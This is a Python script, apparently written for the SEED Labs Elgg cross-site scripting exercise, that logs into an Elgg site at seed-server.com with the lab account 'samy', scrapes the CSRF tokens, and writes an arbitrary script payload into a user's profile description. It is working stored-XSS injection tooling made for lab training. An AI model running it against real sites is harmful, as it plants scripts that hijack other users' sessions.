# -*- coding: utf-8 -*-
"""
elgg_inject.py —— 在 VM 内用 HTTP 表单把 XSS 载荷写进 Elgg 用户的 profile
======================================================================

用法：
    python3 elgg_inject.py probe samy seed          # 只打印登录/编辑页里的表单字段
    python3 elgg_inject.py set   samy seed '<payload>'   # 把 payload 写进 description

说明：
    * 走的是网页自己的表单（先 GET 拿 __elgg_token/__elgg_ts，再 POST 到 /action/...），
      与浏览器提交完全同一条路径；
    * 不在页面上做任何拼接，避免富文本编辑器改写 payload。
"""
import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request

BASE = "http://www.seed-server.com"


def make_opener():
    cj = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))


def get(op, path):
    with op.open(BASE + path, timeout=20) as r:
        return r.read().decode("utf-8", "replace")


def post(op, path, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE + path, data=body)
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    req.add_header("Referer", BASE + "/")
    try:
        with op.open(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def tokens(html):
    tok = re.search(r'name="__elgg_token"\s+value="([^"]+)"', html)
    ts = re.search(r'name="__elgg_ts"\s+value="([^"]+)"', html)
    return (tok.group(1) if tok else None), (ts.group(1) if ts else None)


def login(op, user, pwd):
    html = get(op, "/login")
    tok, ts = tokens(html)
    if not tok:
        print("!! 登录页没找到 token")
        return False
    st, out = post(op, "/action/login",
                   {"username": user, "password": pwd,
                    "__elgg_token": tok, "__elgg_ts": ts})
    print("login status", st)
    return st in (200, 302)


def fields(html):
    return re.findall(r'<(?:input|textarea)[^>]*name="([^"]+)"', html)


def probe(user, pwd):
    op = make_opener()
    login(op, user, pwd)
    html = get(op, "/profile/%s/edit" % user)
    print("edit page bytes:", len(html))
    print("fields:", fields(html))
    m = re.search(r"<textarea[^>]*name=\"description\"[^>]*>(.*?)</textarea>", html, re.S)
    print("current description:", (m.group(1)[:200] if m else None))


def set_desc(user, pwd, payload):
    op = make_opener()
    if not login(op, user, pwd):
        return 1
    html = get(op, "/profile/%s/edit" % user)
    tok, ts = tokens(html)
    if not tok:
        print("!! 编辑页没找到 token")
        return 1
    data = {"__elgg_token": tok, "__elgg_ts": ts,
            "description": payload,
            "briefdescription": "", "accesslevel[description]": "2",
            "accesslevel[briefdescription]": "2"}
    st, out = post(op, "/action/profile/edit", data)
    print("profile edit status", st)
    check = get(op, "/profile/%s" % user)
    print("payload present in profile:", payload.split(">")[0][:30] in check or "alert" in check)
    return 0


if __name__ == "__main__":
    cmd = sys.argv[1]
    if cmd == "probe":
        probe(sys.argv[2], sys.argv[3])
    elif cmd == "set":
        sys.exit(set_desc(sys.argv[2], sys.argv[3], sys.argv[4]))
